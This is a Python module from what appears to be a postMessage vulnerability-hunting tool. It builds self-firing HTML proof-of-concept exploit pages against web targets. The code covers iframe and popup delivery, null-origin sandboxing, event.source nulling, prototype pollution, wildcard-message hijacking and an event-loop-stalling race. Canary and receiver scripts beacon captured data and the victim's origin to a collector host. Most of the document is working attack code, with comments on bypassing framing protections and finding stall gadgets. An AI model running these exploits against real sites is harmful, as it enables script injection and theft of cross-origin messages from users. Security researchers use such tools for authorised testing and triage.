"""
Proof-of-concept generation.

Each finding gets a standalone HTML file that a triager can open with no setup:
it states the target, the handler evidence and the delivery technique, fires the
crafted payload matrix on load, and prints a live log. When a collector is
running, the injected canary also beacons back so execution is proven even if
the payload lands somewhere invisible.

Delivery techniques implemented (one per exploit path):
  iframe          - framable target
  popup           - X-Frame-Options / frame-ancestors bypass via window.open
  null-origin     - sandboxed iframe + popup so e.origin == window.origin ("null")
  source-null     - post from an iframe that is removed, so e.source === null
  proto-pollution - pollute Object.prototype, then send the trigger message
  wildcard-leak   - navigate a nested frame and capture a wildcard postMessage
  blocking-race   - stall the parent, navigate the child, steal the next message
                    (sender-side, like wildcard-leak)
  relay           - abuse an echo gadget on a trusted origin (strict-origin case)
  random-token    - recover Math.random() callback tokens before forging messages
"""

from __future__ import annotations

import html
import json
import os
import re

from . import payloads as P
from . import utils as U

STYLE = """
:root{color-scheme:dark;--bg:#0d1117;--fg:#e6edf3;--mut:#8b949e;--acc:#58a6ff;
--ok:#3fb950;--bad:#f85149;--warn:#d29922;--bd:#30363d;--card:#161b22}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--fg);font:14px/1.55 ui-monospace,
SFMono-Regular,Menlo,Consolas,monospace}
.wrap{max-width:1080px;margin:0 auto;padding:24px}
h1{font-size:19px;margin:0 0 4px}h2{font-size:14px;margin:22px 0 8px;color:var(--acc);
text-transform:uppercase;letter-spacing:.08em}
.sub{color:var(--mut);margin:0 0 18px}
.card{background:var(--card);border:1px solid var(--bd);border-radius:8px;padding:14px 16px;margin:0 0 14px}
table{border-collapse:collapse;width:100%}td{padding:3px 10px 3px 0;vertical-align:top}
td:first-child{color:var(--mut);white-space:nowrap;width:150px}
pre{background:#010409;border:1px solid var(--bd);border-radius:6px;padding:12px;
overflow:auto;max-height:340px;margin:0;white-space:pre-wrap;word-break:break-word}
.badge{display:inline-block;padding:1px 8px;border-radius:20px;font-size:11px;
font-weight:700;letter-spacing:.05em}
.CRITICAL{background:#8957e5;color:#fff}.HIGH{background:var(--bad);color:#fff}
.MEDIUM{background:var(--warn);color:#000}.LOW{background:#1f6feb;color:#fff}
.INFO{background:#30363d;color:var(--mut)}
button{background:var(--acc);color:#04121f;border:0;border-radius:6px;padding:8px 14px;
font:inherit;font-weight:700;cursor:pointer;margin-right:8px}
button.ghost{background:#21262d;color:var(--fg);border:1px solid var(--bd)}
#log{height:260px;overflow:auto;background:#010409;border:1px solid var(--bd);
border-radius:6px;padding:10px;font-size:12px}
.l-ok{color:var(--ok)}.l-bad{color:var(--bad)}.l-warn{color:var(--warn)}.l-mut{color:var(--mut)}
#verdict{padding:12px 16px;border-radius:8px;font-weight:700;margin:0 0 14px;display:none}
#verdict.hit{display:block;background:#0f2b16;border:1px solid var(--ok);color:var(--ok)}
iframe.target{width:100%;height:320px;border:1px solid var(--bd);border-radius:6px;background:#fff}
a{color:var(--acc)}
.k{color:var(--mut)}
"""

RUNTIME = r"""
// A payload may contain "</scr" + "ipt>" (the data:text/html one does). Embedded
// raw into generated markup - a srcdoc, an injected document - it would close the
// script tag it lives in and the PoC would silently do nothing. Anything that
// crosses into markup goes through this instead of JSON.stringify.
function inlineJson(v) {
  return JSON.stringify(v).split('<').join('\\u003c').split('>').join('\\u003e');
}
const LOG = document.getElementById('log');
function log(msg, cls) {
  const d = document.createElement('div');
  d.className = cls || 'l-mut';
  d.textContent = '[' + new Date().toISOString().substr(11, 12) + '] ' + msg;
  LOG.appendChild(d); LOG.scrollTop = LOG.scrollHeight;
}
function proof(msg) {
  const v = document.getElementById('verdict');
  v.className = 'hit'; v.textContent = 'PROOF: ' + msg;
  log(msg, 'l-ok');
}
window.addEventListener('message', function (e) {
  try {
    const s = typeof e.data === 'string' ? e.data : JSON.stringify(e.data);
    log('<- reply from ' + e.origin + ': ' + s.slice(0, 300), 'l-warn');
    if (String(s).indexOf('PMHUNTER-CANARY') !== -1) proof('canary echoed back from ' + e.origin);
  } catch (err) { log('<- reply (unserialisable) from ' + e.origin); }
});
function send(win, msg, label) {
  try {
    win.postMessage(msg, '*');
    log('-> sent [' + label + '] ' + JSON.stringify(msg).slice(0, 220), 'l-mut');
  } catch (err) { log('!! send failed [' + label + ']: ' + err, 'l-bad'); }
}
// `rearm` is optional and only used by a delivery that cannot observe the victim
// leaving: a payload that steers a navigation sink takes the handler with it,
// and every later payload then lands on a document that never had one.
// One re-arm per payload, with a floor: a handler that navigates on a payload
// which missed its key ("location.href = undefined") would otherwise eat a fixed
// budget before the payload that proves the bug is ever sent. A function, not a
// const: this runtime block is emitted above the PAYLOADS declaration.
function maxRearms() { return Math.max(6, PAYLOADS.length); }
function fireAll(getWin, delay, rearm) {
  let i = 0, rearms = 0;
  (function next() {
    if (i >= PAYLOADS.length) { log('matrix complete (' + PAYLOADS.length + ' messages)', 'l-warn'); return; }
    const p = PAYLOADS[i++];
    const w = getWin();
    if (!w) { log('!! no target window yet, retrying', 'l-bad'); setTimeout(next, 500); return; }
    send(w, p.data, p.label);
    if (p.trigger !== undefined && p.trigger !== null) {
      setTimeout(function () { send(w, p.trigger, p.label + ':trigger'); }, 120);
    }
    let wait = delay || 260;
    if (p.nav && rearm && rearms < maxRearms()) {
      rearms++;
      const n = rearms;
      setTimeout(function () { rearm(n); }, wait);
      wait += 2200;              // let the victim come back before the next payload
    }
    setTimeout(next, wait);
  })();
}
"""


def canary_js(fid: str, label: str, collector: str = "") -> str:
    """JS executed inside the victim origin when a payload lands.

    Deliberately contains no double quotes and no whitespace, so the same string
    works inside a double-quoted HTML attribute, inside an unquoted one, and after
    a handler has run the message through JSON.stringify().
    """
    safe = U.safe_label(label)
    beacon = ""
    if collector:
        beacon = ("try{i=document.createElement('img'),i.src='%s/hit?fid=%s&label=%s&o='+"
                  "encodeURIComponent(location.origin)+'&d='+"
                  "encodeURIComponent(document.domain)+'&t='+Date.now()}catch(e){}"
                  % (collector.rstrip("/"), fid, safe))
    return ("(function(){%stry{if(window.top!==window)top.postMessage("
            "'PMHUNTER-CANARY:%s:'+document.domain,'*')}catch(e){}"
            "try{if(window.opener)opener.postMessage("
            "'PMHUNTER-CANARY:%s:'+document.domain,'*')}"
            "catch(e){}try{alert('pmhunter:JS-executed-in:'+document.domain)}catch(e){}})()"
            % (beacon, safe, safe))


def canary_url(fid: str, label: str, collector: str) -> str:
    safe = U.safe_label(label)
    base = collector.rstrip("/") if collector else "https://pmhunter.invalid"
    return f"{base}/hit?fid={fid}&label={safe}&kind=nav"


def _payload_js(lis, fid: str, collector: str, msgs) -> str:
    from . import analyzer as A
    out = []
    for m in msgs:
        cjs = canary_js(fid, m.label, collector)
        curl = canary_url(fid, m.label, collector)
        data_js = P.data_expression(m.value, m.wire, cjs, curl)
        trig_js = ("null" if m.trigger is None
                   else P.data_expression(m.trigger, m.wire, cjs, curl))
        # does this payload steer a navigation sink? A delivery that cannot see
        # the victim leave needs to know before it sends it, not after - the
        # same label reading the analyser uses, so the two cannot disagree.
        nav = (m.targets == "navigation"
               or A.payload_family(m.label, m.targets or "") == "navigation")
        out.append("  {label: %s, data: %s, trigger: %s, nav: %s, note: %s}"
                   % (U.js_str(m.label), data_js, trig_js,
                      "true" if nav else "false", U.js_str(m.note)))
    return "const PAYLOADS = [\n" + ",\n".join(out) + "\n];"


# --------------------------------------------------------------------------
# page chrome
# --------------------------------------------------------------------------

def _page(title: str, subtitle: str, meta_rows, sections: str, script: str,
          buttons: str = "") -> str:
    rows = "\n".join(
        "<tr><td>%s</td><td>%s</td></tr>" % (html.escape(str(k)), v)
        for k, v in meta_rows)
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<title>{html.escape(title)}</title>
<meta name="robots" content="noindex,nofollow">
<style>{STYLE}</style></head>
<body><div class="wrap">
<h1>{html.escape(title)}</h1>
<p class="sub">{subtitle}</p>
<div id="verdict"></div>
<div class="card"><table>{rows}</table></div>
{sections}
<h2>Controls</h2>
<div class="card">{buttons}
<button class="ghost" onclick="document.getElementById('log').innerHTML=''">Clear log</button></div>
<h2>Live log</h2>
<div id="log"></div>
</div>
<script>
{RUNTIME}
{script}
</script></body></html>
"""


def _evidence_section(lis) -> str:
    checks = "\n".join(
        "  - %s: %s\n      weakness: %s\n      bypass:   %s"
        % (c.method, c.evidence, c.weakness or "-", c.bypass or "-")
        for c in (lis.origin_checks + lis.source_checks))
    sinks = "\n".join(
        "  - %s (%s)%s\n      %s" % (s.name, s.category,
                                     " [TAINTED via %s]" % s.taint_via if s.tainted else "",
                                     s.evidence)
        for s in lis.sinks[:8])
    shape = json.dumps({
        "data_kind": lis.shape.data_kind,
        "delimiter": lis.shape.delimiter,
        "required_constants": lis.shape.required,
        "switch_values": lis.shape.switch_values,
        "properties_read": lis.shape.properties,
        "properties_reaching_sink": lis.shape.sink_keys,
        "sink_paths": lis.shape.sink_paths,
    }, indent=2)
    body = lis.body_pretty if len(lis.body_pretty) < 6000 else lis.body_pretty[:6000] + "\n/* ... */"
    return f"""<h2>Handler evidence</h2>
<div class="card"><pre>{html.escape(body)}</pre></div>
<h2>Validation analysis</h2>
<div class="card"><pre>origin verdict: {html.escape(lis.origin_verdict)}
{html.escape(checks or '  (none found)')}

sinks:
{html.escape(sinks or '  (none found)')}

reconstructed message shape:
{html.escape(shape)}</pre></div>"""


def _meta(lis, target: str, technique: str, ctx=None):
    rows = [
        ("Finding ID", html.escape(lis.fid)),
        ("Severity", f'<span class="badge {lis.severity}">{lis.severity}</span> '
                     f'score {lis.score}/100, confidence {lis.confidence}'),
        ("CVSS 3.1", f"{lis.cvss_score} <span class='k'>{html.escape(lis.cvss)}</span>"),
        ("Weakness", f"{lis.cwe} - {html.escape(lis.cwe_title)}"),
        ("Target", f'<a href="{html.escape(target)}" target="_blank">{html.escape(target)}</a>'),
        ("Handler source", html.escape(U.clamp(lis.asset_url, 150)) + f" (line {lis.line})"),
        ("Delivery", html.escape(technique)),
    ]
    if ctx is not None:
        rows.append(("Framing", html.escape(f"{'framable' if ctx.framable else 'NOT framable'} "
                                            f"- {ctx.framable_reason}")))
        rows.append(("CSP", html.escape(getattr(ctx, "csp_note", "") or "-")))
    if lis.csp_blocks_inline:
        rows.append(("CSP caveat",
                     "injected inline handlers are blocked - the markup-only payloads in "
                     "this matrix prove injection with a network callback instead"))
    if lis.opener_gated:
        rows.append(("Note", "handler registers only when window.opener exists - "
                             "use the popup delivery"))
    if lis.origin_reused:
        rows.append(("origin reuse", html.escape(lis.origin_reused)))
    if lis.random_tokens:
        rows.append(("Math.random token", html.escape(lis.random_tokens)))
    return rows


# --------------------------------------------------------------------------
# per-technique builders
# --------------------------------------------------------------------------

def build_iframe(lis, target, msgs, fid, collector, ctx=None) -> str:
    script = _payload_js(lis, fid, collector, msgs) + """
const TARGET = %s;
let f, rearms = 0;          // the re-arm budget comes from the shared runtime
function start() {
  f = document.getElementById('victim');
  if (f.dataset.loaded) { fireAll(() => f.contentWindow, DELAY); return; }
  log('framing target: ' + TARGET);
  // A payload that steers a navigation sink takes the victim off the target -
  // `location.href = d.url` with d.url undefined is enough - and every later
  // payload then lands on a document that never had the handler. The confirmer
  // puts the victim back; a PoC that does not is dead after its first payload,
  // which is how a navigation finding shipped a page that proved nothing.
  f.onload = () => {
    if (!f.dataset.loaded) {
      f.dataset.loaded = '1';
      log('iframe loaded, firing matrix', 'l-warn');
      setTimeout(() => fireAll(() => f.contentWindow, DELAY), 400);
      return;
    }
    if (rearms++ >= maxRearms()) { log('victim navigated away again - giving up', 'l-bad'); return; }
    log('victim navigated away (payload reached a navigation sink) - reloading it '
        + '(' + rearms + '/' + maxRearms() + ')', 'l-warn');
    f.src = TARGET;
  };
  f.src = TARGET;
}
const DELAY = 260;
window.addEventListener('DOMContentLoaded', start);
""" % U.js_str(target)
    sections = _evidence_section(lis) + """
<h2>Victim frame</h2>
<div class="card"><iframe class="target" id="victim" title="target"></iframe></div>"""
    return _page(f"postMessage PoC - {lis.severity} - {U.host_of(target)}",
                 "Delivery: same-page iframe. The target is framed, then the crafted message "
                 "matrix is posted to its window with targetOrigin <code>*</code>.",
                 _meta(lis, target, "iframe", ctx), sections, script,
                 buttons='<button onclick="start()">Re-run matrix</button>')


def build_popup(lis, target, msgs, fid, collector, ctx=None) -> str:
    script = _payload_js(lis, fid, collector, msgs) + """
const TARGET = %s;
let win = null;
function openTarget() {
  win = window.open(TARGET, 'pmhunter_victim', 'width=900,height=650');
  if (!win) { log('!! popup blocked - click the button to allow it', 'l-bad'); return; }
  log('popup opened (the handler now sees window.opener)', 'l-warn');
  setTimeout(() => fireAll(() => win, 320, rearm), 2500);
}
// The iframe page watches its own frame's load event and puts the victim back
// when a payload navigates it away; an opener gets no such event for a
// cross-origin popup - it cannot even read where the window went. What it does
// know is which payloads steer a navigation sink, so the window is re-pointed
// after each of those (and reopened if a payload closed it). Without this the
// popup page was dead after its first navigation payload and the rest of the
// matrix was posted into a document with no handler.
function rearm(n) {
  if (!win || win.closed) {
    log('victim window is gone - reopening it (' + n + '/' + maxRearms() + ')', 'l-warn');
    win = window.open(TARGET, 'pmhunter_victim', 'width=900,height=650');
    return;
  }
  log('re-pointing the victim at the target after a navigation payload ('
      + n + '/' + maxRearms() + ')', 'l-warn');
  try { win.location = TARGET; } catch (e) { log('!! could not re-point: ' + e, 'l-bad'); }
}
""" % U.js_str(target)
    sections = _evidence_section(lis) + """
<h2>Why a popup</h2>
<div class="card"><pre>X-Frame-Options / CSP frame-ancestors stop the iframe delivery, but they do not
stop window.open(). The opened window is still reachable through the returned
handle, and postMessage works exactly the same.

Some SDKs additionally register the message handler only when window.opener is
set, which this delivery satisfies for free.</pre></div>"""
    return _page(f"postMessage PoC (popup) - {lis.severity} - {U.host_of(target)}",
                 "Delivery: <code>window.open()</code>. Framing protections do not apply. "
                 "Click the button (popup blockers require a user gesture).",
                 _meta(lis, target, "popup (window.open)", ctx), sections, script,
                 buttons='<button onclick="openTarget()">Open target and fire matrix</button>')


def build_null_origin(lis, target, msgs, fid, collector, ctx=None) -> str:
    script = _payload_js(lis, fid, collector, msgs) + """
const TARGET = %s;
// A sandboxed iframe without allow-same-origin gets an opaque origin, serialised
// as the string "null". With allow-popups (and without
// allow-popups-to-escape-sandbox) the popup it opens inherits that sandbox, so
// the popup's window.origin is "null" too.  A handler that compares
//     event.origin === window.origin
// therefore compares "null" === "null" and accepts our message.
function start() {
  const f = document.createElement('iframe');
  f.sandbox = 'allow-scripts allow-popups';
  f.style = 'width:100%%;height:120px;border:1px solid #30363d;border-radius:6px';
  f.srcdoc = "<style>body{font:13px monospace;background:#161b22;color:#e6edf3}</style>" +
    "<p>Sandboxed null-origin frame. Click to open the target.</p>" +
    "<button style='font:inherit' onclick='go()'>open target from null origin</button>" +
    "<scr" + "ipt>" +
    // JSON *text* parsed inside the sandbox, never an object literal: in JS
    // source a "__proto__" key sets the prototype instead of creating an own
    // property, and postMessage's structured clone copies own properties only.
    // Re-serialising PAYLOADS into a literal here threw away every
    // prototype-pollution payload on the way into the null-origin frame, so the
    // one PoC page a NULL-ORIGIN + pollution finding ships proved nothing.
    "var P = JSON.parse(" + inlineJson(JSON.stringify(PAYLOADS)) + ");" +
    "function go(){var w=open(" + inlineJson(TARGET) + ");" +
    "parent.postMessage('pmh:opened','*');" +
    "setTimeout(function(){var i=0;(function n(){if(i>=P.length){parent.postMessage('pmh:done','*');return;}" +
    "var p=P[i++];try{w.postMessage(p.data,'*');parent.postMessage('pmh:sent '+p.label,'*')}" +
    "catch(e){parent.postMessage('pmh:err '+e,'*')}" +
    "if(p.trigger!==null&&p.trigger!==undefined){setTimeout(function(){try{w.postMessage(p.trigger,'*')}catch(e){}},120);}" +
    "setTimeout(n,300)})()},2500)}" +
    "</scr" + "ipt>";
  document.getElementById('slot').appendChild(f);
  log('sandboxed null-origin frame created', 'l-warn');
}
window.addEventListener('DOMContentLoaded', start);
""" % U.js_str(target)
    sections = _evidence_section(lis) + """
<h2>Null-origin harness</h2>
<div class="card"><div id="slot"></div></div>"""
    return _page(f"postMessage PoC (null origin) - {lis.severity} - {U.host_of(target)}",
                 "Delivery: sandboxed iframe (<code>allow-scripts allow-popups</code>) opens the "
                 "target, so both sides of an <code>e.origin === window.origin</code> check "
                 'evaluate to the string <code>"null"</code>.',
                 _meta(lis, target, "null-origin sandbox + popup", ctx), sections, script)


def build_source_null(lis, target, msgs, fid, collector, ctx=None) -> str:
    script = _payload_js(lis, fid, collector, msgs) + """
const TARGET = %s;
let win = null;
// event.source is a weak identity check: post the message from a helper iframe and
// remove that iframe immediately.  By the time the receiver runs its handler the
// source window is gone and it observes event.source === null.  With a loose
// comparison (==) null == undefined also holds, which is what makes DOM-clobbering
// chains (making the compared window undefined) work.
function openTarget() {
  win = window.open(TARGET, 'pmhunter_victim', 'width=900,height=650');
  log('target opened; waiting for load before the source-null sends', 'l-warn');
  setTimeout(fireNulled, 2500);
}
function fireNulled() {
  let i = 0;
  (function next() {
    if (i >= PAYLOADS.length) { log('matrix complete', 'l-warn'); return; }
    const p = PAYLOADS[i++];
    const fr = document.createElement('iframe');
    fr.style.display = 'none';
    document.body.appendChild(fr);
    try {
      fr.contentWindow.parentPayload = p;
      fr.contentWindow.eval('window.parent.__win.postMessage(window.parentPayload.data, "*")');
      log('-> sent with nulled source [' + p.label + ']', 'l-mut');
    } catch (err) { log('!! ' + err, 'l-bad'); }
    fr.remove();               // <- this is what nulls event.source
    setTimeout(next, 300);
  })();
}
Object.defineProperty(window, '__win', { get: () => win });
""" % U.js_str(target)
    sections = _evidence_section(lis) + """
<h2>Technique</h2>
<div class="card"><pre>1. open the target and keep the window handle
2. create a same-origin helper iframe
3. postMessage to the target *from inside that iframe*
4. remove the iframe in the same tick
   -> the receiver's handler sees event.source === null

Pair with DOM clobbering when the handler compares against a specific window
(e.g. `e.source == window.calc.contentWindow`): clobbering
document.getElementById with `&lt;img name=getElementById&gt;` makes that
expression undefined, and `null == undefined` is true.</pre></div>"""
    return _page(f"postMessage PoC (source nulling) - {lis.severity} - {U.host_of(target)}",
                 "Delivery: message posted from a helper iframe that is removed immediately, so "
                 "<code>event.source</code> is <code>null</code> when the handler runs.",
                 _meta(lis, target, "source-nulling iframe", ctx), sections, script,
                 buttons='<button onclick="openTarget()">Open target and fire nulled matrix</button>')


def build_proto(lis, target, msgs, fid, collector, ctx=None) -> str:
    script = _payload_js(lis, fid, collector, msgs) + """
const TARGET = %s;
let f;
function start() {
  f = document.getElementById('victim');
  f.onload = () => { log('target loaded - polluting, then triggering', 'l-warn');
                     setTimeout(() => fireAll(() => f.contentWindow, 700), 400);
                     setTimeout(explainSilence, 700 * (PAYLOADS.length + 1) + 2500); };
  f.src = TARGET;
}
// A silent log would read as "not vulnerable", which is the one thing it does not
// mean here: the pollution lands in the target's own realm and the same-origin
// policy stops this page from reading it back. Say so instead of saying nothing.
function explainSilence() {
  if (document.getElementById('verdict').className === 'hit') return;
  log('matrix sent, no callback. That is expected for pollution alone: the ' +
      'property is set inside the target origin and cross-origin JS cannot read ' +
      'it back. Check Object.prototype.pmhPolluted in the target\\'s own console, ' +
      'or see the confirmation evidence in report.md, where the browser ' +
      'instrumentation observed the pollution directly.', 'l-warn');
}
window.addEventListener('DOMContentLoaded', start);
""" % U.js_str(target)
    sections = _evidence_section(lis) + """
<h2>Victim frame</h2>
<div class="card"><iframe class="target" id="victim" title="target"></iframe></div>
<h2>Confirming the pollution</h2>
<div class="card"><pre>Cross-origin JS cannot read the frame, so confirm inside the target's own console:

    Object.prototype.pmhPolluted        // -> 1 when the probe landed
    ({}).pmhPolluted

The second message in each pair is the trigger: pollution is silent until the
application re-reads the polluted property. Gadgets that turn pollution into
script execution are library-specific - jQuery $.extend / lodash merge with
`innerHTML`, `template`, `src` and `srcdoc` keys are the usual first tries.</pre></div>"""
    return _page(f"postMessage PoC (prototype pollution) - {lis.severity} - {U.host_of(target)}",
                 "Delivery: pollution message followed by a trigger message, both posted into "
                 "the framed target.",
                 _meta(lis, target, "iframe + prototype pollution", ctx), sections, script,
                 buttons='<button onclick="start()">Re-run</button>')


def _sender_meta(issue, target: str, fid: str, delivery: str):
    """Meta rows for a sender-side finding (the page leaks, it does not receive)."""
    return [
        ("Finding ID", html.escape(fid)),
        ("Severity", f'<span class="badge {issue.severity}">{issue.severity}</span>'),
        ("CVSS 3.1", f"{issue.cvss_score} <span class='k'>{html.escape(issue.cvss)}</span>"),
        ("Weakness", "CWE-201 - information exposure through a sent message"),
        ("Target", html.escape(target)),
        ("Sender", html.escape(U.clamp(issue.asset_url, 150)) + f" (line {issue.line})"),
        ("Sensitive hints", html.escape(", ".join(issue.sensitive_hints) or "-")),
        ("Delivery", html.escape(delivery)),
    ]


def _sender_evidence_section(issue) -> str:
    return ("<h2>Sender evidence</h2>\n"
            '<div class="card"><pre>%s</pre></div>' % html.escape(issue.evidence))


def build_wildcard_leak(issue, target, fid, collector, ctx=None) -> str:
    """Capture a message the target sends with targetOrigin '*'."""
    script = """
const TARGET = %s;
const COLLECTOR = %s;
let f;
// The target sends a message with targetOrigin '*'. Cross-origin script API access
// still allows *writing* a child frame's location, so we navigate the frame that is
// supposed to receive the message to our own origin.  Once the replacement document
// is ours, the wildcard message is delivered to us.
const FRAMABLE = %s;
const RECEIVER = new URL('receiver.html', location.href).href;
const hijacked = new Set();
let victimWin = null;
function start() {
  log('receiver: ' + RECEIVER, 'l-mut');
  if (FRAMABLE) {
    f = document.getElementById('victim');
    f.src = TARGET;
    victimWin = null;
    log('framed target, waiting for its nested frames', 'l-warn');
  } else {
    log('target refuses framing - click "Open target" to use the popup variant', 'l-warn');
    return;
  }
  hunt(() => f.contentWindow);
}
function openTarget() {
  victimWin = window.open(TARGET, 'pmh_victim', 'width=1000,height=700');
  if (!victimWin) { log('!! popup blocked - allow popups and retry', 'l-bad'); return; }
  log('target opened in a popup. We are its opener, so any message it sends to ' +
      'window.opener with targetOrigin "*" arrives here directly.', 'l-warn');
  hunt(() => victimWin, true);
}
// Navigate each nested frame exactly once: re-navigating in a loop keeps
// destroying the receiver document before its listener is installed.
function hunt(getWin, isPopup) {
  let tries = 0, blocked = 0;
  const iv = setInterval(() => {
    tries++;
    try {
      const w = getWin();
      const n = w.length;
      for (let i = 0; i < n; i++) {
        if (hijacked.has(i)) continue;
        try {
          w[i].location = RECEIVER + '?slot=' + i;
          hijacked.add(i);
          log('navigated nested frame ' + i + ' to the receiver', 'l-warn');
        } catch (e) {
          blocked++;
          if (blocked === 1) {
            log('frame ' + i + ' navigation blocked: ' + e, 'l-bad');
            if (isPopup) {
              log('Expected: a page may only navigate a window it is an ancestor of, ' +
                  'the opener of, or same-origin with. We opened the popup, not its ' +
                  'nested frame, so this variant only works when the target posts to ' +
                  'its opener (watch the log) - the nested-frame variant needs framing.',
                  'l-warn');
            }
          }
          if (blocked > 8) { clearInterval(iv); log('stopping the navigation probe', 'l-mut'); }
        }
      }
    } catch (e) { log('probe error: ' + e, 'l-bad'); }
    if (tries > 60) { clearInterval(iv); log('probe finished', 'l-mut'); }
  }, 200);
}
window.addEventListener('message', (e) => {
  const s = typeof e.data === 'string' ? e.data : JSON.stringify(e.data);
  if (s && s.indexOf('pmh:leak') === 0) {
    proof('captured a wildcard postMessage: ' + s.slice(0, 400));
    return;
  }
  // in popup mode we are the opener: anything the target sends us with a wildcard
  // targetOrigin is itself the leak
  try {
    if (victimWin && e.source === victimWin && e.origin === new URL(TARGET).origin) {
      proof('the target posted to its opener (us) from ' + e.origin + ': ' +
            String(s).slice(0, 400));
    }
  } catch (err) {}
});
window.addEventListener('DOMContentLoaded', start);
""" % (U.js_str(target), U.js_str(collector or ""),
       "true" if (ctx is None or ctx.framable) else "false")
    framable = ctx is None or ctx.framable
    rows = _sender_meta(issue, target, fid,
                        "iframe (target is framable)" if framable else
                        "popup - framing is blocked, so open the target and hunt its "
                        "nested frames from the window handle")
    sections = _sender_evidence_section(issue) + """
<h2>Preconditions</h2>
<div class="card"><pre>1. the message must be sent with targetOrigin '*', and
2. the window it is sent to must be one we control the document of.

A page may only navigate a window it is an ancestor of, the opener of, or
same-origin with. That decides which variant applies:

  target is framable        -> frame it and navigate its nested receiver frame
                               (we are an ancestor: allowed)
  framing blocked           -> we can still open it as a popup, but we are NOT an
                               ancestor of its nested frames, so navigating them is
                               refused. This variant therefore only pays off when
                               the target posts to window.opener (that is us) or to
                               a window it opened.

If the sender uses an exact targetOrigin, neither variant works - the browser
refuses to deliver the message to a window whose current origin differs.</pre></div>
<h2>Victim frame</h2>
<div class="card"><iframe class="target" id="victim" title="target"></iframe></div>"""
    return _page(f"postMessage leak PoC - {issue.severity} - {U.host_of(target)}",
                 "Delivery: get a handle on the target (iframe, or popup when framing is "
                 "blocked), navigate the nested receiver frame to our origin, then receive "
                 "the wildcard message ourselves. Serve this file from the pmhunter collector "
                 "so <code>receiver.html</code> is reachable.",
                 rows, sections, script,
                 # the primary button must match the delivery this target allows:
                 # a popup needs a user gesture, so it cannot be started on load
                 buttons=('<button onclick="start()">Re-run (iframe)</button>'
                          '<button class="ghost" onclick="openTarget()">'
                          'Open target in a popup</button>'
                          if framable else
                          '<button onclick="openTarget()">Open target in a popup '
                          'and hunt its frames</button>'
                          '<button class="ghost" onclick="start()">Try the iframe '
                          'variant anyway</button>'))


def build_receiver(collector: str = "") -> str:
    """Page the nested frame is navigated to - it steals whatever arrives."""
    beacon = ("try{new Image().src=%s+'/hit?fid=leak&label=wildcard&d='+"
              "encodeURIComponent(payload)}catch(e){}" % U.js_str(collector.rstrip("/"))
              ) if collector else ""
    return """<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>pmhunter receiver</title><style>%s</style></head><body><div class="wrap">
<h1>pmhunter receiver</h1><p class="sub">Any postMessage delivered here is captured and
reported to the opener/parent. This document replaces the frame that was supposed to
receive the target's wildcard message.</p>
<div id="log"></div></div>
<script>
const LOG=document.getElementById('log');
function log(m){const d=document.createElement('div');d.textContent=m;LOG.appendChild(d);}
log('receiver armed at ' + location.origin);
window.addEventListener('message', function (e) {
  var payload;
  try { payload = typeof e.data === 'string' ? e.data : JSON.stringify(e.data); }
  catch (err) { payload = String(e.data); }
  log('captured from ' + e.origin + ': ' + payload);
  %s
  // This document is nested inside the victim page, which is itself nested inside
  // the PoC page - so the capture has to be reported to top (and to the opener when
  // the popup delivery was used), not only to the direct parent.
  var note = 'pmh:leak ' + e.origin + ' ' + payload;
  [parent, top, opener].forEach(function (w) {
    try { if (w && w !== window) w.postMessage(note, '*'); } catch (err) {}
  });
});
</script></body></html>
""" % (STYLE, beacon)


def build_blocking_race(issue, target, fid, collector, ctx=None) -> str:
    """Steal a wildcard message the page sends to its own child frame.

    The sender-side counterpart of the wildcard leak: where that one needs the
    target to be framable (so we are an ancestor of the receiving frame and may
    navigate it), this one works from a popup. We are not an ancestor of the
    target's nested frames, so the navigation only lands while the parent's event
    loop is stalled - between the frame being created and the secret being posted
    into it.
    """
    script = """
const TARGET = %s;
const RECEIVER = new URL('receiver.html', location.href).href;
let win = null;
// 1. open the target and let it build its child frame
// 2. stall the parent inside a synchronous gadget reachable from its own message
//    handler (a loose == against a huge transferable, a loop over an
//    attacker-controlled length, a debug leftover)
// 3. while the parent's event loop is stuck, navigate the child to our receiver
// 4. when the parent resumes it posts the secret with targetOrigin '*' - and the
//    document now sitting in that frame is ours
function openTarget() {
  win = window.open(TARGET, 'pmhunter_victim', 'width=900,height=650');
  if (!win) { log('!! popup blocked - allow popups and retry', 'l-bad'); return; }
  log('target opened; stalling in 2s', 'l-warn');
  setTimeout(stall, 2000);
}
function stall() {
  if (!win) { log('!! open the target first', 'l-bad'); return; }
  try {
    const buf = new Uint8Array(1e7);
    win.postMessage(buf, '*', [buf.buffer]);       // transfer, do not copy
    log('sent a 10MB transferable to the loose-comparison gadget', 'l-warn');
  } catch (e) { log('transfer failed: ' + e, 'l-bad'); }
  try { win.postMessage({ slow: 5e8 }, '*'); } catch (e) {}
  try { win.postMessage({ type: 'share', files: { length: 5e8 } }, '*'); } catch (e) {}
  race();
}
function race() {
  let tries = 0, landed = 0;
  const iv = setInterval(() => {
    tries++;
    try {
      for (let i = 0; i < win.length; i++) {
        try { win[i].location = RECEIVER + '?slot=' + i; landed++; } catch (e) {}
      }
    } catch (e) {}
    if (tries > 400) {
      clearInterval(iv);
      log('race finished after ' + tries + ' attempts (' + landed + ' navigations ' +
          'accepted). Nothing captured means the stall gadget did not hold the ' +
          'parent - read its own handler and find one that blocks.', 'l-warn');
    }
  }, 5);
  log('racing the child frames while the parent is stalled', 'l-warn');
}
window.addEventListener('message', (e) => {
  const s = typeof e.data === 'string' ? e.data : JSON.stringify(e.data);
  if (s && s.indexOf('pmh:leak') === 0) {
    proof('captured the message the target meant for its own child frame: ' +
          s.slice(0, 400));
  }
});
""" % U.js_str(target)
    sections = _sender_evidence_section(issue) + """
<h2>Tuning the race</h2>
<div class="card"><pre>The window is only a few milliseconds wide:
  - poll win.length / frames.length so you navigate the moment the child exists
  - reuse one popup across attempts to cut navigation jitter
  - tune the delays for the browser and hardware you are testing on
  - if the secret is sent on a timer rather than on frame creation, stall later

Blocking gadgets worth hunting for in the parent's own handler:
  e.data == "string"                (loose == coerces a 10MB Uint8Array)
  for (i=0; i&lt;e.data.files.length; i++)   (loop over an attacker length)
  if (e.data.slow) for (...)         (debug leftovers)

Without a blocking gadget this technique does not apply - and the finding is
then the wildcard targetOrigin alone, which needs the framable variant.</pre></div>"""
    return _page(f"postMessage leak PoC (blocking race) - {issue.severity} - "
                 f"{U.host_of(target)}",
                 "Delivery: open the target, stall its event loop inside a synchronous "
                 "gadget, and navigate the child frame to this origin before the secret "
                 "is posted into it. Advanced - expect to tune the timings.",
